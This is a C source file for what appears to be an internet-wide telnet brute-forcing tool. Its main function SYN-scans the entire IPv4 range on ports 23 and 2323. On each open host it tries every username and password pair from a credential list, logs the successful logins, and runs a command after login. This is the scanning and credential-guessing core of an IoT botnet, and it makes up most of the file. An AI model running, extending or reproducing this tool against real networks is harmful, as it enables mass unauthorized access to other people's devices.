#include <math.h>
#include "synblast/logging/logging.h"
#include "synblast/pump/ctx.h"
#include "pairs.h"
#include "telnet.h"

#include <stdatomic.h>
#include <stdbool.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <uv.h>

typedef struct {
    syn_scan_ctx_t *ctx;
    uint64_t timeout_ms;
    const char *cmd;
} consumer_args_t;

typedef struct {
    uv_loop_t *loop;
    uv_async_t async_handle;
    uv_timer_t scan_wait_poll;
    consumer_args_t consumer_args;
    syn_scan_ctx_t ctx;
    atomic_size_t mem;
    size_t max_mem;
    HANDLE scan_wait_thread;
    bool scan_wait_done;
} app_t;

typedef struct {
    app_t *app;
    scan_target_t *target;
    const char *addr;
} consume_pair_args_t;

static bool memory_limit_reached(app_t *app)
{
    return app && atomic_load_explicit(&app->mem, memory_order_relaxed) >= app->max_mem;
}

static void on_task_freed(void *user_data, size_t freed_bytes)
{
    if (user_data) {
        app_t *app = (app_t *)user_data;
        atomic_fetch_sub_explicit(&app->mem, freed_bytes, memory_order_relaxed);
        uv_async_send(&app->async_handle);
    }
}

static bool should_close_uv(app_t *app)
{
    if (!app)
        return false;

    if (!app->scan_wait_done && app->scan_wait_thread &&
        WaitForSingleObject(app->scan_wait_thread, 0) == WAIT_OBJECT_0)
        app->scan_wait_done = true;

    if (!app->scan_wait_done ||
        atomic_load_explicit(&app->mem, memory_order_relaxed) != 0)
        return false;

    AcquireSRWLockExclusive(&app->ctx.open_popper_lock);
    bool open_targets_empty = app->ctx.open.len == 0;
    ReleaseSRWLockExclusive(&app->ctx.open_popper_lock);
    return open_targets_empty;
}

static void on_auth_failure(const char *addr, int port,
                            const char *username, const char *password)
{
    info_m(1, "%s[-] Authentication failed -> %s:%d | %s:%s%s\n",
           ANSI_RED, addr, port, username, password, ANSI_RESET);
}

static void on_auth_success(const char *addr, int port,
                            const char *username, const char *password)
{
    info_m(1, "%s[+] Login success -> %s:%d | %s:%s%s\n",
           ANSI_GREEN, addr, port, username, password, ANSI_RESET);
}

static int format_ipv4(const uint8_t ip[4], char *buf, size_t cap)
{
    if (!ip || !buf || cap == 0)
        return -1;
    return snprintf(buf, cap, "%u.%u.%u.%u",
                    (unsigned)ip[0], (unsigned)ip[1],
                    (unsigned)ip[2], (unsigned)ip[3]);
}

static void start_telnet_for_pair(const auth_pair_t *pair, void *userdata)
{
    consume_pair_args_t *args = (consume_pair_args_t *)userdata;
    if (!pair || !args || !args->app || !args->target ||
        memory_limit_reached(args->app))
        return;

    telnet_state_t *state = telnet_task_new();
    if (!state)
        return;

    telnet_try_login(args->app->loop, state, NULL, args->addr,
                     (int)args->target->port,
                     args->app->consumer_args.timeout_ms,
                     pair->user, pair->pswd,
                     args->app->consumer_args.cmd, NULL,
                     on_auth_failure, on_auth_success);

    size_t accounted_bytes = telnet_track_task(state, on_task_freed, args->app);
    atomic_fetch_add_explicit(&args->app->mem, accounted_bytes, memory_order_relaxed);
}

static void consume(app_t *app, scan_target_t *target)
{
    if (!app || !target || !app->loop || memory_limit_reached(app))
        return;

    char addr[16];
    if (format_ipv4(target->ip, addr, sizeof(addr)) < 0)
        return;

    //info_m(1, "about to start telnet session for %s:%u", addr, target->port);
    consume_pair_args_t args = { .app = app, .target = target, .addr = addr };
    pairs_for_all(start_telnet_for_pair, &args);
}

static void consumer(uv_async_t *handle)
{
    if (!handle || !handle->data)
        return;

    app_t *app = (app_t *)handle->data;
    syn_scan_ctx_t *ctx = app->consumer_args.ctx;
    if (!ctx || !app->loop)
        return;

    scan_target_t target;
    while (!memory_limit_reached(app) && syn_scan_pop(ctx, &target) == 0)
        consume(app, &target);

    if (should_close_uv(app)) {
        uv_timer_stop(&app->scan_wait_poll);
        uv_close((uv_handle_t *)&app->scan_wait_poll, NULL);
        uv_close((uv_handle_t *)&app->async_handle, NULL);
    }
}

static void on_scan_wait_poll(uv_timer_t *timer)
{
    if (timer && timer->data) {
        app_t *app = (app_t *)timer->data;
        consumer(&app->async_handle);
    }
}

static void on_target_found(uint32_t ip, uint16_t port, void *user_data)
{
    (void)ip;
    (void)port;
    if (!user_data)
        return;

    uv_async_t *handle = (uv_async_t *)user_data;
    app_t *app = (app_t *)handle->data;
    if (!memory_limit_reached(app))
        uv_async_send(handle);
}

int main(void)
{
    logger_init(LOG_MANDATORY_INFO);
    info_m(1, "starting the syn scanner...");

    app_t *app = calloc(1, sizeof(*app));
    if (!app)
        return 1;

    atomic_init(&app->mem, 0);
    app->max_mem = 250000000;
    app->loop = uv_default_loop();
    app->consumer_args = (consumer_args_t){
        .ctx = &app->ctx,
        .timeout_ms = 5000,
        .cmd = "hello from libuv!"
    };
    app->async_handle.data = app;
    uv_async_init(app->loop, &app->async_handle, consumer);

    char *key = "const uint8_t *key";
    if (syn_scan_init_ctx_flat(&app->ctx, "0.0.0.0/0", "23, 2323", 50,
                               PICKER_FLAG_NONE, 63232, (uint8_t *)key,
                               strlen(key) - 1, 100000, 20, 1, 100, 1024,
                               NULL, NULL, on_target_found, &app->async_handle) == 0) {
        char ctx_info[2048];
        if (syn_ctx_sprintf(&app->ctx, ctx_info, sizeof(ctx_info)) >= 0)
            info_m(1, "Scan configuration:\n%s", ctx_info);

        if (uv_timer_init(app->loop, &app->scan_wait_poll) != 0) {
            error("Failed to initialize scanner wait poll timer");
            return 1;
        }
        app->scan_wait_poll.data = app;
        uv_timer_start(&app->scan_wait_poll, on_scan_wait_poll, 100, 100);

        app->scan_wait_thread = syn_scan_wait_async(
            &app->ctx, SYN_SCAN_WAIT_ALL,
            INFINITE, INFINITE, INFINITE, 1000);
        if (!app->scan_wait_thread) {
            error("Failed to start scanner wait thread; waiting synchronously");
            syn_scan_wait(&app->ctx, SYN_SCAN_WAIT_ALL,
                          INFINITE, INFINITE, INFINITE, 1000);
            app->scan_wait_done = true;
        }

        info_m(1, "about to run the uv loop");
        uv_run(app->loop, UV_RUN_DEFAULT);
        if (app->scan_wait_thread) {
            WaitForSingleObject(app->scan_wait_thread, INFINITE);
            CloseHandle(app->scan_wait_thread);
        }
        free(app);
        return 0;
    }

    info_m(1, "Failed to initialize syn scanner");
    free(app);
    return 1;
}
